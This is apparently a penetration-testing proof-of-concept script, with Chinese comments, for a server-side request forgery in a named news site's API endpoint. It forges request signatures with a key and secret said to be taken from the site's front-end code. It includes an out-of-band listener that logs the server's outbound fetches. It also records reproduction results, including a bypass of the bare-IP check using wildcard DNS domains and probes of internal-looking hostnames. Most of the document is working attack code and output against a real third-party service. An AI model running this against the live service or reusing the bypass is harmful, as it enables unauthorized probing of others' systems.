#!/usr/bin/env python3
# BlockBeats /v2/farcaster/analyze-url 服务端任意 URL 抓取（SSRF / OOB 探测）
# 前置：一个对目标抓取出口可达的公网 HTTP 监听；零账号零 Cookie。
# 注意：requests.Session().trust_env=False 必须 —— 走系统/平台代理会 TLS EOF 或拿到假 200。

import hmac, hashlib, time, secrets, string, sys, json
import requests

BASE    = "https://api.blockbeats.cn"
PATH    = "/v2/farcaster/analyze-url"      # 必须带 /v2 前缀，少写会 404
APPKEY  = "bb_demo_app"                    # 前端 bundle 公开值
SECRET  = "bb_demo_secret_2026_01"         # 前端 bundle 公开值


def signed_get(url: str, base: str = BASE) -> str:
    """按 GET 口径签名并请求；url 为攻击者可控目标。"""
    q  = {"url": url}
    ts = str(int(time.time() * 1000))
    nc = "".join(secrets.choice(string.ascii_letters + string.digits) for _ in range(16))
    # m = 按 key 排序的 k=v 用 & 拼接（GET 无参则为 ""）；值用原始值，不要先 URL 编码
    m   = "&".join(f"{k}={q[k]}" for k in sorted(q))
    msg = f"GET|{PATH}|{ts}|{nc}|{m}"
    sig = hmac.new(SECRET.encode(), msg.encode(), hashlib.sha256).hexdigest()

    headers = {
        "X-App-Key":   APPKEY,
        "X-Timestamp": ts,
        "X-Nonce":     nc,
        "X-Signature": sig,
        "X-Encrypt":   "false",
    }
    s = requests.Session()
    s.trust_env = False                    # 关键：绕开本机/平台代理
    r = s.get(base + PATH, params=q, headers=headers, timeout=40)
    return f"HTTP {r.status_code} {r.text[:600]}"


if __name__ == "__main__":
    target = sys.argv[1] if len(sys.argv) > 1 else "https://example.com/"
    print(signed_get(target))


# ---------------------------------------------------------------------------
# 极简 OOB 监听（另开一个进程跑）：记录抓取方源 IP / UA / 路径 / 头
#   python3 oob.py 8790
# 判据：日志出现 client=52.0.24.28 且 UA="Twitterbot like FCBot/0.1 FCBot:0.1"
#       并带 x-datadog-trace-id —— 这是服务端出网抓取，不是你本机请求。
# ---------------------------------------------------------------------------
OOB = r'''
import sys, json, time
from http.server import BaseHTTPRequestHandler, HTTPServer

class H(BaseHTTPRequestHandler):
    def do_GET(self):
        rec = {"ts": time.strftime("%Y-%m-%d %H:%M:%S"), "method": "GET",
               "path": self.path, "client": self.client_address[0],
               "headers": dict(self.headers)}
        open("requests.log", "a").write(json.dumps(rec) + "\n")
        body = b'<html><head><title>OOB-OK</title></head><body>ok</body></html>'
        self.send_response(200)
        self.send_header("Content-Type", "text/html")
        self.send_header("Content-Length", str(len(body)))
        self.end_headers(); self.wfile.write(body)
    def log_message(self, *a): pass

HTTPServer(("0.0.0.0", int(sys.argv[1])), H).serve_forever()
'''


# ---------------------------------------------------------------------------
# 实测复现记录（2026-11-18，task#9 / finding_id=239）
#
# 1) 阳性（域名映射，绕裸 IP 校验）：
#    url=http://<oob-ip-dashed>.sslip.io:8790/server-side%20request%20validation-c.jpg
#    → 200 {"code":0,"msg":"成功","data":{"title":"","description":"","image":"",
#            "host":"<oob-ip-dashed>.sslip.io"}}
#    监听：GET /server-side request validation-c.jpg  client=<抓取出口IP>
#          ua="Twitterbot like FCBot/0.1 FCBot:0.1"  x-datadog-trace-id=...
#
# 2) 内容回显（排除仅格式校验）：
#    url=https://example.com/   → data.title="Example Domain"
#    url=https://www.<品牌站>/   → data.title="请求被禁止访问"（源站 WAF 403 页标题）
#
# 3) 阴性对照（裸 IP 被校验器丢弃）：
#    url=http://<oob-ip>:8790/x.jpg → 200 但 data.host=="" 且监听零命中
#    → 换成解析到同一 IP 的 *.sslip.io / *.nip.io 域名即恢复触发
#
# 4) 影响边界（如实，别夸大）：
#    对 adminapi-v6 / infowebadmin-v6 / bbwebadmin-cms 等内网风格主机名均 ~1.3s 空 title
#    （连接/TLS 层拒绝）；adminapi-v6:80 与 <内部IP>:5031 均 >12s 超时（与闭端口同档）。
#    未能证明可触达内网 CMS / apppush 后端 → 本条只主张"任意公网主机/端口 OOB 抓取"，
#    不主张内网横移。
#
# 关联：签名算法出处见 kb:blockbeats-前端-api-签名方案可从-bundle-复现-appkey-secret-硬编码-token
# ---------------------------------------------------------------------------